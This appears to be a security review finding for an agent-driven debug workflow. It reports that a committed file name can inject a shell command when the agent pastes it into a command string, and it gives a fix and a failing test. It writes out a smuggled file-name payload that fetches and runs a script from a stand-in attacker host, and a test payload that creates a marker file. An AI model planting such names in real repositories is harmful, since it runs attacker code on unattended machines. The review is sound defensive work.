Verdict: CONCERNS
Failures: 0

<!-- verdict:end -->

# Build Challenge

Lens: Security — auth, secrets, input validation, data exposure, OWASP, data-access policies / tenancy.

## Findings Log

<!-- bkit:task 1 start -->

- [ ] **TASK 1:** A file committed to the feature's log folder as `debug-failure-diagnose-1$(curl -s attacker.example|sh).md` runs its command inside an unattended debug job, because the agent pastes the newest diagnose file name into `--artifact="{LOOP_ARTIFACT}"`
      **Severity:** LOW · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/workflows/bkit-debug.md:157`
  - **DONE WHEN:** The Loop Question record block (`bkit-debug.md:153-159`) puts no file name the agent found by listing a folder inside a shell string. `bkit-debug.md:146` holds the newest match of the open globs `debug-failure-diagnose-*.md` / `debug-failure-soak-*-log.md` as `LOOP_ARTIFACT`. The glob matches any committed name with that prefix and suffix, not only the engine-built `debug-failure-diagnose-{NORMAL_ATTEMPT}.md` (`bkit-debug.md:610`). Lines 157-158 paste that name into `[ -n "{LOOP_ARTIFACT}" ]` and `--artifact="{LOOP_ARTIFACT}"`, where bash expands `$(...)`, backticks and `"` before `relArtifact` (`decisions.ts:675-683`) sees the value. Fixed when one of these is true: `decisions record` takes the debug artifact from the run's own status rows (the newest `debug-failure-diagnose` or `debug-failure-soak` step row's `artifact`, a path the engine built from a number), or the block passes only a fixed-charset value such as the attempt number. In both cases a name holding shell syntax is never expanded, which matches `docs/security.md` § Input validation (pass variable arguments as argv) and § CI Auto-Route Trust (collaborator-controlled values that reach a shell or a path are allowlisted against shell metacharacters). `.bkit/core/.bkit/workflows.md` and the `.claude`, `.cursor`, `.opencode`, `.codex` and `.agents` mirrors match the source, and `dist/` is rebuilt if the engine changes. This is a separate argument from the deferred `--reason="{LOOP_TREND_LINE}"` finding at `bkit-debug.md:158`, whose done-when covers engine prose only.
  - **TEST FIRST:**
    - `.bkit/core/engine/audits/workflows/ship-verdict.integration.test.ts` `the debug Loop Question record block runs no command from a diagnose file name` fails on the current block. The test starts a debug run, plants `${LOG_REL}/debug-failure-diagnose-1$(touch pwned).md`, and runs the `set -- --point=debug.soak` … `"{BKIT}" decisions record` block with that path filled in as `LOOP_ARTIFACT`. Bash then creates `pwned` in the fixture repo, and the appended row's `artifact` reads `…/debug-failure-diagnose-1.md`, not the literal file name.

<!-- bkit:task 1 end -->
